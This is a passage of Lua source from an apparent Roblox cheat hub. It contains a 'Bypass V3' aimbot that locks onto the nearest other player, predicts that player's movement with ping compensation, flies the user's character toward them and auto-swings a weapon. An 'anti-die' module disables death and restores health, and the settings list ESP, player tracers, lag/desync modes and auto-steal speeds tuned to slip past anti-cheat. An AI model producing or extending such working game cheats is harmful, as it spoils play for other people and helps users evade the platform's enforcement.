    local function getTarget(root)
        local now = tick()
        local lock = M._v3_targetLock
        local cur = lock.target
        local curHum = cur and cur.Parent and cur.Parent:FindFirstChildOfClass("Humanoid")
        if cur and (not curHum or curHum.Health <= 0 or not lock.owner
            or lock.owner.Parent ~= Players or lock.owner.Character ~= cur.Parent) then
            cur, lock.target, lock.owner = nil, nil, nil
        end
        if now - lock.lastScan >= 0.10 or not cur then
            lock.lastScan = now
            local nearest, bestDist, owner = nil, math.huge, nil
            for _, p in ipairs(Players:GetPlayers()) do
                if p ~= LP and p.Character then
                    local tr = p.Character:FindFirstChild("HumanoidRootPart")
                    local ph = p.Character:FindFirstChildOfClass("Humanoid")
                    if tr and ph and ph.Health > 0 then
                        local d = (root.Position - tr.Position).Magnitude
                        if d < bestDist then bestDist, nearest, owner = d, tr, p end
                    end
                end
            end
            if nearest and (not cur or bestDist < (root.Position - cur.Position).Magnitude * 0.75) then
                lock.target, lock.owner = nearest, owner
                return nearest
            end
        end
        return cur
    end

    local function swingAt(target)
        if _G.__BubbleAutoSwingEnabled == false or not target then return end
        local char = LP.Character
        local bat = char and _L.findSwingTool()
        if not bat then return end
        if bat.Parent ~= char then
            local hum = char:FindFirstChildOfClass("Humanoid")
            if hum then pcall(hum.EquipTool, hum, bat) end
        end
        if bat.Parent ~= char then return end
        if _G.__BubblePerfectHitEnabled == true and _G.__BubblePerfectHitSwing then
            _G.__BubblePerfectHitSwing(bat, target, HIT_DIST)
        elseif bat.Enabled then
            pcall(bat.Activate, bat)
        end
    end

    local function createSphere()
        local model = Instance.new("Model")
        model.Name = "BubbleBypassV3Sphere"
        local function makePart(sz, col, tr)
            local p = Instance.new("Part")
            p.Anchored = true; p.CanCollide = false; p.CastShadow = false
            p.CanQuery = false; p.CanTouch = false
            p.Material = Enum.Material.Neon; p.Shape = Enum.PartType.Block
            p.Size = sz; p.Color = col; p.Transparency = tr; p.Parent = model
            return p
        end
        local cube = makePart(Vector3.new(1.2, 1.2, 1.2), Color3.fromRGB(255, 60, 60), 0.55)
        local ringX = makePart(Vector3.new(0.06, 2.6, 2.6), Color3.fromRGB(255, 60, 60), 0.15)
        local ringY = makePart(Vector3.new(2.6, 0.06, 2.6), Color3.fromRGB(255, 60, 60), 0.15)
        local ringZ = makePart(Vector3.new(2.6, 2.6, 0.06), Color3.fromRGB(255, 60, 60), 0.15)
        local light = Instance.new("PointLight", cube); light.Color = Color3.fromRGB(255, 60, 60); light.Range = 14; light.Brightness = 4
        local att0 = Instance.new("Attachment", cube)
        local att1 = Instance.new("Attachment", cube); att1.Position = Vector3.new(0, 0.8, 0)
        local trail = Instance.new("Trail")
        trail.Attachment0 = att0; trail.Attachment1 = att1
        trail.Lifetime = 0.18; trail.MinLength = 0; trail.FaceCamera = true
        trail.Color = ColorSequence.new({
            ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 60, 60)),
            ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255, 60, 60)),
            ColorSequenceKeypoint.new(1, Color3.new(1, 1, 1)),
        })
        trail.Transparency = NumberSequence.new({
            NumberSequenceKeypoint.new(0, 0.1, 0),
            NumberSequenceKeypoint.new(1, 1, 0),
        })
        trail.WidthScale = NumberSequence.new({
            NumberSequenceKeypoint.new(0, 1, 0),
            NumberSequenceKeypoint.new(1, 0, 0),
        })
        trail.Parent = cube
        M._v3Sphere = { model = model, cube = cube, ringX = ringX, ringY = ringY, ringZ = ringZ, angle = 0 }
        return M._v3Sphere
    end

    -- Never use the previous character's trajectory for a new target.
    local function resetPrediction()
        table.clear(M._v3_velHistory); table.clear(M._v3_accelHistory)
        table.clear(M._v3_aerialVelHist); table.clear(M._v3_vertVelHist)
        M._v3_smoothedVel, M._v3_aerialSmooth = Vector3.zero, Vector3.zero
        M._v3_airTime, M._v3_lastTargetPos, M._v3_targetVel = 0, nil, Vector3.zero
        M._v3_obsTracker.target, M._v3_obsTracker.pos = nil, nil
        M._v3_command, M._v3_activeDownState = nil, nil
        resetStrafe()
    end

    local function releaseTarget(stopping)
        local pose = M._v3_activeDownState
        if drivenHumanoid and drivenHumanoid.Parent then drivenHumanoid.AutoRotate = originalAutoRotate end
        drivenHumanoid, originalAutoRotate = nil, nil
        bypassLVClear()
        if M._v3Sphere and M._v3Sphere.model then M._v3Sphere.model.Parent = nil end
        if pose and pose.root.Parent == LP.Character and pose.root.Parent and not pose.root.Anchored
            and pose.hum.Health > 0 and not pose.hum.Sit and not dropActive() then
            local root = pose.root
            root.CFrame = CFrame.lookAt(root.Position, root.Position + pose.upDir)
            root.AssemblyLinearVelocity = stopping and Vector3.zero or Vector3.new(0, root.AssemblyLinearVelocity.Y, 0)
            root.AssemblyAngularVelocity = Vector3.zero
        end
        if _L.cancelPerfectHit then _L.cancelPerfectHit() end
        M._v3_targetLock.target, M._v3_targetLock.owner, M._v3_targetLock.lastScan = nil, nil, 0
        resetPrediction()
    end

    function M._startV3Core()
        resetPrediction()
        M._v3LastHit = -math.huge
        local rp = RaycastParams.new()
        rp.FilterType = Enum.RaycastFilterType.Exclude
        createSphere()

        M._v3Conn = RunService.PreSimulation:Connect(function(dt)
            if not running then return end
            dt = dt or (1/60); if dt <= 0 then dt = 1/60 end
            dt = math.clamp(dt, 1/240, 0.2)
            local char = LP.Character
            local root = char and char:FindFirstChild("HumanoidRootPart")
            local hum = char and char:FindFirstChildOfClass("Humanoid")
            if not root or not hum or hum.Health <= 0 or hum.Sit or root.Anchored or dropActive() then
                if drivenHumanoid then releaseTarget() end
                return
            end
            if drivenHumanoid and (drivenHumanoid ~= hum or root ~= M._v3_velocityRoot) then releaseTarget() end
            local target = getTarget(root)
            if not target then
                if drivenHumanoid then releaseTarget() end
                return
            end
            if not drivenHumanoid then drivenHumanoid, originalAutoRotate = hum, hum.AutoRotate end
            if M._v3_obsTracker.target ~= target then
                resetPrediction()
                _L.cancelPerfectHit()
                rp.FilterDescendantsInstances = {char, target.Parent}
            end
            hum.AutoRotate = false
            if hum.PlatformStand then hum.PlatformStand = false end
            if not char:FindFirstChildOfClass("Tool") then
                local tool = _L.findSwingTool()
                if tool then pcall(hum.EquipTool, hum, tool) end
            end

            -- === V2 prediction pipeline ===
            local tPos = target.Position
            local myPos = root.Position
            if M._v3_lastTargetPos then
                local rawVel = (tPos - M._v3_lastTargetPos) / dt
                local hVel = Vector3.new(rawVel.X, 0, rawVel.Z)
                if hVel.Magnitude > 80 then
                    rawVel = Vector3.new((hVel.Unit * 80).X, rawVel.Y, (hVel.Unit * 80).Z)
                end
                push(M._v3_accelHistory, (rawVel - M._v3_targetVel) / dt, 4)
                push(M._v3_vertVelHist, rawVel.Y, 5)
                M._v3_targetVel = rawVel
                M._v3_smoothedVel = M._v3_smoothedVel:Lerp(rawVel, VEL_SMOOTH)
                push(M._v3_velHistory, rawVel, 8)
            end
            M._v3_lastTargetPos = tPos

            local gr = workspace:Raycast(target.Position, Vector3.new(0, -100, 0), rp)
            local isAirborne = (gr == nil)
            if isAirborne then
                M._v3_airTime = M._v3_airTime + dt
                push(M._v3_aerialVelHist, M._v3_targetVel, 6)
                M._v3_aerialSmooth = M._v3_aerialSmooth:Lerp(M._v3_targetVel, AERIAL_SMOOTH)
            else
                M._v3_airTime = 0; table.clear(M._v3_aerialVelHist); M._v3_aerialSmooth = Vector3.zero
            end
            local isTrulyAirborne = isAirborne and M._v3_airTime >= MIN_AIRBORNE
            local avgVel = avgVec(M._v3_velHistory)
            local avgAccel = avgVec(M._v3_accelHistory)
            local avgYVel = avgY(M._v3_vertVelHist)
            local erratic = isErratic(M._v3_velHistory)
            local infJump = isInfJump(M._v3_velHistory)
            local isJumping = math.abs(M._v3_targetVel.Y) > JUMP_THRESHOLD

            local predVel = M._v3_targetVel
            local predAccel = avgAccel
            if infJump then
                local ah = Vector3.new(avgVel.X, 0, avgVel.Z)
                predVel = Vector3.new(ah.X, M._v3_targetVel.Y * 0.5, ah.Z)
                predAccel = Vector3.new(avgAccel.X * 0.5, 0, avgAccel.Z * 0.5)
            elseif isTrulyAirborne then
                local ah = avgVec(M._v3_aerialVelHist)
                predVel = Vector3.new(
                    M._v3_aerialSmooth.X * 0.6 + ah.X * 0.4,
                    avgYVel,
                    M._v3_aerialSmooth.Z * 0.6 + ah.Z * 0.4
                )
                predAccel = Vector3.zero
            elseif erratic then
                predVel = Vector3.new(M._v3_smoothedVel.X, M._v3_targetVel.Y, M._v3_smoothedVel.Z)
                predAccel = Vector3.new(avgAccel.X * 0.7, 0, avgAccel.Z * 0.7)
            end

            local ping = 0.1
            pcall(function()
                local p = LP:GetNetworkPing()
                if p and p > 0 and p < 1 then ping = p end
            end)
            local serverDelay = ping + 1/60
            local predictedPos
            if isTrulyAirborne then
                local hv = Vector3.new(predVel.X, 0, predVel.Z) * 0.95
                local vertDisp = predVel.Y * serverDelay - 0.5 * 196.2 * serverDelay * serverDelay
                predictedPos = tPos + hv * serverDelay + Vector3.new(0, vertDisp, 0)
            else
                predictedPos = tPos + predVel * serverDelay
                if predAccel.Magnitude > 1 then
                    predictedPos = predictedPos + predAccel * 0.3 * serverDelay * serverDelay * 0.5
                end
            end
            local interceptPoint = predictedPos
            local hVel2 = Vector3.new(predVel.X, 0, predVel.Z)
            local leadDist = math.clamp(tonumber(_G.__BubbleAimbotDistance) or 2, -30, 30)
            if hVel2.Magnitude > 1 then
                interceptPoint = interceptPoint + hVel2.Unit * leadDist
            end

            -- === V2 sphere visual ===
            if M._v3Sphere and M._v3Sphere.cube then
                local sp = M._v3Sphere
                if not sp.model.Parent then sp.model.Parent = workspace end
                sp.angle = (sp.angle or 0) + dt * 2.8
                local cf = CFrame.new(interceptPoint) * CFrame.Angles(sp.angle * 0.7, sp.angle, sp.angle * 1.3)
                sp.cube.CFrame = cf
                sp.ringX.CFrame = cf * CFrame.Angles(0, 0, 0)
                sp.ringY.CFrame = cf * CFrame.Angles(math.pi/2, 0, 0)
                sp.ringZ.CFrame = cf * CFrame.Angles(0, math.pi/2, 0)
                local pulse = 0.45 + math.sin(tick() * 6) * 0.15
                sp.cube.Transparency = pulse
                sp.ringX.Transparency = 0.1 + math.sin(tick() * 4 + 1) * 0.08
                sp.ringY.Transparency = 0.1 + math.sin(tick() * 4 + 2) * 0.08
                sp.ringZ.Transparency = 0.1 + math.sin(tick() * 4 + 3) * 0.08
            end

            -- === V1 obs tracker + strafe detector ===
            local trackPos, obsFlat, obsVertSpeed = updateObsTracker(target, dt)
            local strafeNow = updateStrafeDetector(target, obsFlat, tick())

            -- === Chase velocity: V2 direction capped to FOLLOW_SPEED + V1 velocity-follow + V1 strafe clamp ===
            local direction = interceptPoint - myPos
            local spd = _L.v3Speed(FOLLOW_SPEED)
            if isJumping then spd = spd * JUMP_SPEED_BOOST end
            if infJump then spd = spd * 1.2 end
            spd = math.min(spd, MAX_SPEED)

            local desiredXZ
            if direction.Magnitude > 1 then
                desiredXZ = Vector3.new(direction.Unit.X, 0, direction.Unit.Z) * spd
            else
                desiredXZ = Vector3.new(0, 0, 0)
            end
            -- V1 velocity-follow (only kicks in close, same formula as V1)
            desiredXZ = desiredXZ + obsFlat * math.clamp(1 - direction.Magnitude / 8, 0, 1)
            if strafeNow then
                desiredXZ = clampStrafeLateral(desiredXZ, trackPos.X, myPos.X, obsFlat.X)
            end
            if desiredXZ.Magnitude > MAX_SPEED then
                desiredXZ = desiredXZ.Unit * MAX_SPEED
            end
            M._v3_command = { root = root, target = target, horizontal = desiredXZ }

            -- === Vertical: V1 height + V2 vertical velocity blend ===
            local _bypassY = tonumber(_G.__BubbleBypassYAxis)
            if _bypassY == nil then _bypassY = 7 end
            local desiredHeight = tPos.Y + math.clamp(_bypassY, -30, 30)
            local yVel = (desiredHeight - myPos.Y) * 11 + obsVertSpeed * 0.55 + predVel.Y * 0.4
            if hum.FloorMaterial ~= Enum.Material.Air then yVel = math.max(yVel, 11) end
            yVel = math.clamp(yVel, -65, 90)

            -- === Apply horizontal via LV (V1) ===
            bypassLVSet(root, desiredXZ.X, desiredXZ.Z)
            root.AssemblyLinearVelocity = Vector3.new(root.AssemblyLinearVelocity.X, yVel, root.AssemblyLinearVelocity.Z)

            -- Bubble's inverted target-facing pose; refresh the bearing every 0.1 s.
            local now, pos = tick(), root.Position
            local pose = M._v3_activeDownState
            if not pose or now - pose.lastFaceAt >= 0.1 then
                local flatFace = Vector3.new(tPos.X - pos.X, 0, tPos.Z - pos.Z)
                local face = flatFace.Magnitude > 0.05 and flatFace.Unit or Vector3.new(0, 0, -1)
                pose = { root = root, hum = hum, upDir = face, lastFaceAt = now }
                M._v3_activeDownState = pose
            end
            root.CFrame = CFrame.lookAt(pos, pos + Vector3.new(0, -1, 0), pose.upDir)
            root.AssemblyAngularVelocity = Vector3.zero

            -- Bubble's 0.12 s activation delay also covers the shorter swing lock.
            local actualDist = (tPos - myPos).Magnitude
            if actualDist <= _L.swingRange(HIT_DIST) and now - M._v3LastHit >= ACTIVATION_DELAY then
                M._v3LastHit = now
                swingAt(target)
            end
        end)

        -- V1 render lock (reapplies down CFrame each frame)
        M._v3Render = RunService.RenderStepped:Connect(function()
            if not running or not M._v3_activeDownState then return end
            local root = M._v3_activeDownState.root
            local hum = M._v3_activeDownState.hum
            if not root or not root.Parent or not hum or not hum.Parent or hum.Health <= 0 or hum.Sit or root.Anchored or dropActive() then return end
            hum.AutoRotate = false; hum.PlatformStand = false
            local pos = root.Position
            local downCF = CFrame.lookAt(pos, pos + Vector3.new(0, -1, 0), M._v3_activeDownState.upDir)
            root.CFrame = CFrame.new(pos) * downCF.Rotation
            root.AssemblyAngularVelocity = Vector3.zero
        end)

        -- V1 post-sim recovery
        M._v3Recovery = RunService.PostSimulation:Connect(function()
            local state = M._v3_command
            if not state or not running or dropActive() then return end
            local char = LP.Character
            local hum = char and char:FindFirstChildOfClass("Humanoid")
            local root = char and char:FindFirstChild("HumanoidRootPart")
            local targetHum = state.target.Parent and state.target.Parent:FindFirstChildOfClass("Humanoid")
            if root ~= state.root or not hum or hum.Health <= 0 or hum.Sit or root.Anchored or not targetHum or targetHum.Health <= 0 then return end
            local current = root.AssemblyLinearVelocity
            local actual = Vector3.new(current.X, 0, current.Z)
            local command = state.horizontal
            if command.Magnitude > MAX_SPEED then command = command.Unit * MAX_SPEED end
            if command.Magnitude > 1 and (actual - command).Magnitude > 10 and (actual:Dot(command.Unit) < command.Magnitude - 6 or actual.Magnitude > MAX_SPEED + 1) then
                root.AssemblyLinearVelocity = Vector3.new(command.X, current.Y, command.Z)
            end
        end)
    end

    function M._stopV3Core()
        if M._v3Conn then pcall(function() M._v3Conn:Disconnect() end); M._v3Conn = nil end
        if M._v3Render then pcall(function() M._v3Render:Disconnect() end); M._v3Render = nil end
        if M._v3Recovery then pcall(function() M._v3Recovery:Disconnect() end); M._v3Recovery = nil end
        releaseTarget(true)
        if M._v3Sphere then M._v3Sphere.model:Destroy(); M._v3Sphere = nil end
    end

    function M.Start()
        if running or not exoticRuntimeState.alive then return end
        running = true
        local ok, err = pcall(M._startV3Core)
        if not ok then M.Stop(); error(err, 0) end
    end
    function M.Stop()
        if not running then return end
        running = false
        M._stopV3Core()
    end
    function M.IsRunning()
        return running
    end
    function M.Toggle(val)
        if val == nil then val = not running end
        if val then M.Start() else M.Stop() end
        return running
    end

    _G.__BubbleBypassV3Aimbot = M
    _G.BubbleBypassV3Aimbot = M
    _G.__ExoticTrackStopper(function()
        M.Stop()
        if _G.__BubbleBypassV3Aimbot == M then _G.__BubbleBypassV3Aimbot = nil end
        if _G.BubbleBypassV3Aimbot == M then _G.BubbleBypassV3Aimbot = nil end
    end)
end
-- End BubbleHub Bypass V3.
	end)
	if not okEngines then
		warn("[Fall] Bubble aimbot engines failed to load: ", engErr)
	end
end -- bubble aimbot engines wrapper
	_L.EXOTIC_INTRO_IMAGE = "https://files.catbox.moe/46utcm.jpeg"
	_L.EXOTIC_CUBE_LOGO = "rbxassetid://98501424874447"
	_G.__ExoticCubeLogo = _L.EXOTIC_CUBE_LOGO
	_G.__ExoticIntroImage = _L.EXOTIC_INTRO_IMAGE
	_G["_ExoticHub_UI_ColorTheme"] = _G["_ExoticHub_UI_ColorTheme"] or "black"
	_G.__ExoticAccentColor = function()
		local ct = _G["_ExoticHub_UI_ColorTheme"]
		if _G.__ExoticHalloweenMode == true then return Color3.fromRGB(255, 126, 26) end
		if ct == "azure" then return Color3.fromRGB(56, 189, 248) end
		if ct == "green" then return Color3.fromRGB(52, 211, 153) end
		if ct == "blue" then return Color3.fromRGB(37, 99, 235) end
		if ct == "red" then return Color3.fromRGB(239, 68, 68) end
		if ct == "pink" then return Color3.fromRGB(255, 105, 180) end
		if ct == "yellow" then return Color3.fromRGB(255, 214, 0) end
		if ct == "grey" or ct == "gray" then return Color3.fromRGB(160, 160, 170) end
		if ct == "black" or ct == "bw" then return Color3.fromRGB(255, 255, 255) end
		return Color3.fromRGB(139, 92, 246)
	end
	_G.__ExoticIsLightColor = function(c)
		if typeof(c) ~= "Color3" then return false end
		return (c.R * 0.299 + c.G * 0.587 + c.B * 0.114) > 0.55
	end
	_G.__ExoticContrastText = function(bg)
		if type(_G.__ExoticIsLightColor) == "function" and _G.__ExoticIsLightColor(bg) then
			return Color3.fromRGB(12, 12, 14) -- black text on white/light
		end
		return Color3.fromRGB(255, 255, 255)
	end
	_G.__ExoticButtonFill = function()
		local ct = tostring(_G["_ExoticHub_UI_ColorTheme"] or "")
		if ct == "black" or ct == "bw" then
			return Color3.fromRGB(36, 36, 42)
		end
		local a = Color3.fromRGB(139, 92, 246)
		pcall(function()
			if type(_G.__ExoticAccentColor) == "function" then
				local c = _G.__ExoticAccentColor()
				if typeof(c) == "Color3" then a = c end
			end
		end)
		return a
	end
	_G.__ExoticBWTitleText = "GUI"
	_G.__ExoticAttachBWTitleText = function(img, fontSize)
		if not img or img:FindFirstChild("BWTitleText") then return end
		local t = Instance.new("TextLabel")
		t.Name = "BWTitleText"
		t.BackgroundTransparency = 1
		t.Size = UDim2.new(1, 0, 1, 0)
		t.Font = Enum.Font.FredokaOne
		t.Text = _G.__ExoticBWTitleText
		t.TextColor3 = Color3.fromRGB(240, 240, 240)
		t.TextScaled = true
		t.ZIndex = img.ZIndex + 1
		t.Parent = img
		local pad = Instance.new("UITextSizeConstraint")
		pad.MaxTextSize = fontSize or 28
		pad.Parent = t
		local function refresh()
			local ct = _G["_ExoticHub_UI_ColorTheme"]
			t.Visible = false
		end
		img:GetPropertyChangedSignal("Image"):Connect(refresh)
		refresh()
	end
	_G.__ExoticAutoGrabV2ImageId = _L.EXOTIC_INTRO_IMAGE
	_G.__ExoticDuelsIntroPlayed = true
	_G.__ExoticSkipIntro = function() end -- kept as no-op so the Intro Skip toggle can't error
	_G.__ExoticIntroSound = nil
	_G.__ExoticIntroGui = nil
	do
	local traversalJobs = {}
	local traversalConnection = nil
	local function ensureTraversalRunner()
	if traversalConnection then return end
	traversalConnection = RunService.Heartbeat:Connect(function()
	local deadline = os.clock() + 0.00045
	local processedCount = 0
	while traversalJobs[1] and processedCount < 70 and os.clock() < deadline do
	local job = traversalJobs[1]
	if job.cancelled or (job["continue"] and not job["continue"]()) then
	table.remove(traversalJobs, 1)
	else
	local object = job.pending[#job.pending]
	if not object then
	table.remove(traversalJobs, 1)
	else
	job.pending[#job.pending] = nil
	pcall(job.apply, object)
	processedCount = processedCount + 1
	local ok, children = pcall(function() return object:GetChildren() end)
	if ok then
	for _, child in ipairs(children) do job.pending[#job.pending + 1] = child end
	end
	if traversalJobs[2] then
	table.remove(traversalJobs, 1)
	traversalJobs[#traversalJobs + 1] = job
	end
	end
	end
	end
	if not traversalJobs[1] then
	traversalConnection:Disconnect()
	traversalConnection = nil
	end
	end)
	_G.__ExoticTrackConn(traversalConnection)
	end
	_G.__ExoticWalkDescendantsBatched = function(roots, apply, shouldContinue)
	local job = { pending = {}, apply = apply, continue = shouldContinue, cancelled = false }
	if typeof(roots) == "Instance" then roots = { roots } end
	for _, root in ipairs(roots or {}) do
	if root then
	local ok, children = pcall(function() return root:GetChildren() end)
	if ok then for _, child in ipairs(children) do job.pending[#job.pending + 1] = child end end
	end
	end
	traversalJobs[#traversalJobs + 1] = job
	ensureTraversalRunner()
	return function() job.cancelled = true end
	end
	_G.__ExoticTrackStopper(function()
	for _, job in ipairs(traversalJobs) do job.cancelled = true end
	traversalJobs = {}
	if traversalConnection then traversalConnection:Disconnect(); traversalConnection = nil end
	end)
	end
	_L.CONFIG_FILE = "ExoticHub_UI_Config.txt"
	do
	local antiDieEnabled = false
	local antiDieStopped = false
	_G.__ExoticAntiDieGuiEnabled = nil
	local antiDieCharConns = {}
	local antiDieCharAddedConn = nil
	local function clearCharEntry(char, restore)
	local entry = antiDieCharConns[char]
	if entry then
	if entry.healthConn then pcall(function() entry.healthConn:Disconnect() end) end
	if entry.diedConn then pcall(function() entry.diedConn:Disconnect() end) end
	if entry.cleanupConn then pcall(function() entry.cleanupConn:Disconnect() end) end
	antiDieCharConns[char] = nil
	end
	if restore and char and char.Parent then
	pcall(function()
	local hum = char:FindFirstChildOfClass("Humanoid")
	if hum then
	hum.BreakJointsOnDeath = true
	hum:SetStateEnabled(Enum.HumanoidStateType.Dead, true)
	end
	end)
	end
	end
	local function applyAntiDieToCharacter(char)
	if not char or not char.Parent then return end
	local hum = char:FindFirstChildOfClass("Humanoid")
	if not hum then return end
	clearCharEntry(char, false)
	hum.BreakJointsOnDeath = false
	hum:SetStateEnabled(Enum.HumanoidStateType.Dead, false)
	local entry = { humanoid = hum }
	entry.healthConn = hum:GetPropertyChangedSignal("Health"):Connect(function()
	if antiDieEnabled and antiDieCharConns[char] == entry and hum.Health <= 0 then
	hum.Health = hum.MaxHealth
	end
	end)
	entry.diedConn = hum.Died:Connect(function()
	task.defer(function()
	if antiDieEnabled and antiDieCharConns[char] == entry and hum and hum.Parent then
	hum.BreakJointsOnDeath = false
	hum:SetStateEnabled(Enum.HumanoidStateType.Dead, false)
	hum.Health = hum.MaxHealth
	end
	end)
	end)
	entry.cleanupConn = char.AncestryChanged:Connect(function()
	if not char.Parent then
	clearCharEntry(char, false)
	end
	end)
	antiDieCharConns[char] = entry
	end
	local function setAntiDieEnabled(enabled)
	enabled = enabled == true
	if enabled == antiDieEnabled then return end
	antiDieEnabled = enabled
	if enabled then
	if not antiDieCharAddedConn then
	antiDieCharAddedConn = Player.CharacterAdded:Connect(function(char)
	task.wait(0.2)
	if antiDieEnabled and char and char.Parent then
	applyAntiDieToCharacter(char)
	end
	end)
	end
	local char = Player.Character
	if char and char.Parent and not antiDieCharConns[char] then
	applyAntiDieToCharacter(char)
	end
	else
	for char in pairs(antiDieCharConns) do
	clearCharEntry(char, true)
	end
	end
	end
	local antiDieSources = { toggle = false, autobat = false }
	local function refreshAntiDie()
	if antiDieStopped then return end
	local manual = antiDieSources.toggle
	if _G.__ExoticAntiDieGuiEnabled then manual = _G.__ExoticAntiDieGuiEnabled() == true end
	setAntiDieEnabled(manual or antiDieSources.autobat)
	end
	_G.__ExoticAntiDieSource = function(source, enabled)
	if antiDieStopped or antiDieSources[source] == nil then return end
	antiDieSources[source] = enabled == true
	refreshAntiDie()
	end
	_G.__ExoticAntiDieSet = function(enabled)
	_G.__ExoticAntiDieSource("autobat", enabled)
	end
	_G.__ExoticAntiDieIsEnabled = function() return antiDieEnabled end
	_G.__ExoticTrackStopper(function()
	antiDieStopped = true
	antiDieSources.toggle = false
	antiDieSources.autobat = false
	setAntiDieEnabled(false)
	end)
	local antiDieCharAddedTracked = false
	local _antiDieOrigSet = setAntiDieEnabled
	setAntiDieEnabled = function(enabled)
	_antiDieOrigSet(enabled)
	if antiDieCharAddedConn and not antiDieCharAddedTracked then
	antiDieCharAddedTracked = true
	_G.__ExoticTrackConn(antiDieCharAddedConn)
	end
	end
	local antiDieTickAcc = 0
	_G.__ExoticTrackConn(RunService.Heartbeat:Connect(function(dt)
	if antiDieStopped then return end
	antiDieTickAcc = antiDieTickAcc + (dt or 0)
	if antiDieTickAcc >= 0.35 then
	antiDieTickAcc = 0
	refreshAntiDie()
	end
	if not antiDieEnabled then return end
	local char = Player.Character
	local hum = char and char.Parent and char:FindFirstChildOfClass("Humanoid")
	if not hum then return end
	local entry = antiDieCharConns[char]
	if not entry or entry.humanoid ~= hum then applyAntiDieToCharacter(char) end
	if hum.BreakJointsOnDeath then hum.BreakJointsOnDeath = false end
	if hum:GetStateEnabled(Enum.HumanoidStateType.Dead) then
	hum:SetStateEnabled(Enum.HumanoidStateType.Dead, false)
	end
	if hum.Health <= 0 then hum.Health = hum.MaxHealth end
	end))
	end
	FeatureToggles = FeatureToggles or {}
for _, _rm in ipairs({"Skeleton ESP", "Purple Sky", "Saturated Colors"}) do
	toggleStates = toggleStates or {}
	toggleStates[_rm] = false
	if FeatureToggles then FeatureToggles[_rm] = false end
end
	local toggleStates = {}
	_L.transientToggles = {
	["Aimbot"] = true,
	["Autoplay"] = true,
	["Lagger"] = true,
	}
	_L.mobileFeatures = {
	["Aimbot"] = true,
	["Drop"] = true,
	["TP Down"] = true,
	["Autoplay"] = true,
	["ESP Players"] = true,
	["Player Tracers"] = true,
	}
	_L.mobileShortcutStates = {}
	_L.mobileBtnPlaced = {}
	for featName, _ in pairs(_L.mobileFeatures) do
	_L.mobileShortcutStates[featName] = false
	_L.mobileBtnPlaced[featName] = true
	end
	if featureName == "Toggle UI" then
	bindPill.Visible = true
	bindPill.Position = UDim2.new(1, -48, 0.5, -10)
	end
	local speedValues = {
	NormalBoost = 60,
	NormalSteal = 30,
	NormalAimbot = 58,
	LaggerBoost = 15,
	LaggerSteal = 24.5,
	LaggerCarrySpeed = 24.5,
	LaggerAimbot = 58,
	DesyncBoost = 59,
	DesyncSteal = 29,
	DesyncAimbot = 56,
	MobileButtonScale = (tonumber(_G.__VYSE_MobileBtnScale) or 1.0),
	FOV = 90,
	StretchIntensity = 0.75,
	CypherAimbotApproachSpeed = 57,
	HardHitRange = 10,
	AutoTPDownHeight = 20,
	InfJumpPower = 55,
	}
	local customSpeeds = {}
	local autoStealValues = {
	Radius      = 60,
	Duration    = 1.33,
	DelayRadius = 8,
	StopPercent = 75,
	}
	local autoStealMode = "v1"
	local selectedMode = "Normal"
	local violetteSkinMode = "1"
	local batSkinMode = "Default"
	-- Fall combat settings. Keep the original config keys: TP Bat and Auto Steal
	-- have independent version numbers and are not part of this selector.
	_L.aimModes = {
		Normal = { mode = "NORMAL", version = 2, bubble = "Normal Aimbot", controller = _G.__BubbleNormalAimbot },
		Bypass = { mode = "BYPASS", version = 2, bubble = "Bypass Aimbot", controller = _G.__BubbleBypassAimbot },
		["Bypass V3"] = { mode = "BYPASS", version = 3, bubble = "Bypass v3", controller = _G.__BubbleBypassV3Aimbot },
	}
	function _L.setAimChoice(choice)
		local mode = _L.aimModes[choice]
		if not mode then return false end
		_L.aimChoice = choice
		_L.batAimbotMode = mode.mode
		_G._AdaptBatMode, _G._AdaptBatVersion = mode.mode, mode.version
		_G.__BubbleAimbotMode = mode.bubble
		return true
	end
	_L.setAimChoice("Normal")
	function _L.setHardHitRange(value)
		value = tonumber(value) or 10
		if value ~= value or math.abs(value) == math.huge then value = 10 end
		value = math.clamp(math.floor(value + 0.5), 1, 100)
		speedValues.HardHitRange = value
		_G.__BubbleHardHitRange = value
		return value
	end
	-- End Fall combat settings.
	_L.batSkinModeLabels = { ["Default"] = "DEFAULT", ["Abyss Blue"] = "BLUE", ["Venom Green"] = "GREEN", ["Royal Gold"] = "GOLD", ["Velvet Rose"] = "ROSE", ["Crimson Night"] = "CRIMSON", ["RGB"] = "RGB" }
	local selectedIntroMusicIndex = 1
	local normalSpeed = 60
	local carrySpeed = 30
	local laggerSpeed = 15
	local speedToggled = false
	local normalCarryManualOverride, normalCarrySelected = false, false
	local laggerCarryManualOverride, laggerCarrySelected = false, false
	local toggleSpeedPair = nil
	-- Speed cycle locked to V1 (Visible Hub style)
	_G._RaVeSpeedMethod = "V1"
	local carrySpeedMode = "v1"
	_G._RaVeSpeedMethod = "V1"
	_G.__ExoticSpeedEngine = "V1"
	local laggerEnabled = false
	function _L.v3Speed(fallback)
		if selectedMode == "Lagger" or laggerEnabled then
			return tonumber(_G.__BubbleLaggerAimbotSpeed) or tonumber(speedValues.LaggerAimbot) or 40
		end
		return tonumber(_G.__BubbleAimbotSpeed) or fallback
	end
	local lastMoveDir = Vector3.new(0, 0, 0)
	_L.MOVE_KEYS = {
	[Enum.KeyCode.W] = true, [Enum.KeyCode.A] = true, [Enum.KeyCode.S] = true, [Enum.KeyCode.D] = true,
	[Enum.KeyCode.Up] = true, [Enum.KeyCode.Left] = true, [Enum.KeyCode.Down] = true, [Enum.KeyCode.Right] = true,
	}
	_L._prevSpeed = false
	local FeatureKeybinds = {
	Aimbot = nil,
	Drop = nil,
	Autoplay = nil,
	["TP Down"] = nil,
	["Carry Speed"] = nil,
	["Speed Boost"] = nil,
	}
	local listeningBindBtn = nil
	_L.listeningFeature = nil
	_L._allBindBtns = {}
	local _featureToggleMap = {}
	local toggleVisualUpdaters = {}
	local toggleStateSetters = {}
	local ragdollCounterPaused = false
	local FeaturePostToggle = FeaturePostToggle or {}
	local FPSLabel = nil
	local PingLabel = nil
	local StatsRightFps = nil
	local StatsRightPing = nil
	_G = _G or {}
	_G.__ExoticDropMode = "Jump Drop"
	_G["_ExoticHub_UI_Data"] = _G["_ExoticHub_UI_Data"] or {}
	_L.mobileButtonPositions = {}
	local quickButtonPositions = {}
	_G.__ExoticButtonsSize = 1
	_G.__ExoticGuiScale = _G.__ExoticGuiScale or 1
	_G.__ExoticButtonsShape = _G.__ExoticButtonsShape or "Rectangle"
	_G.__ExoticGuiPositionResetters = {}
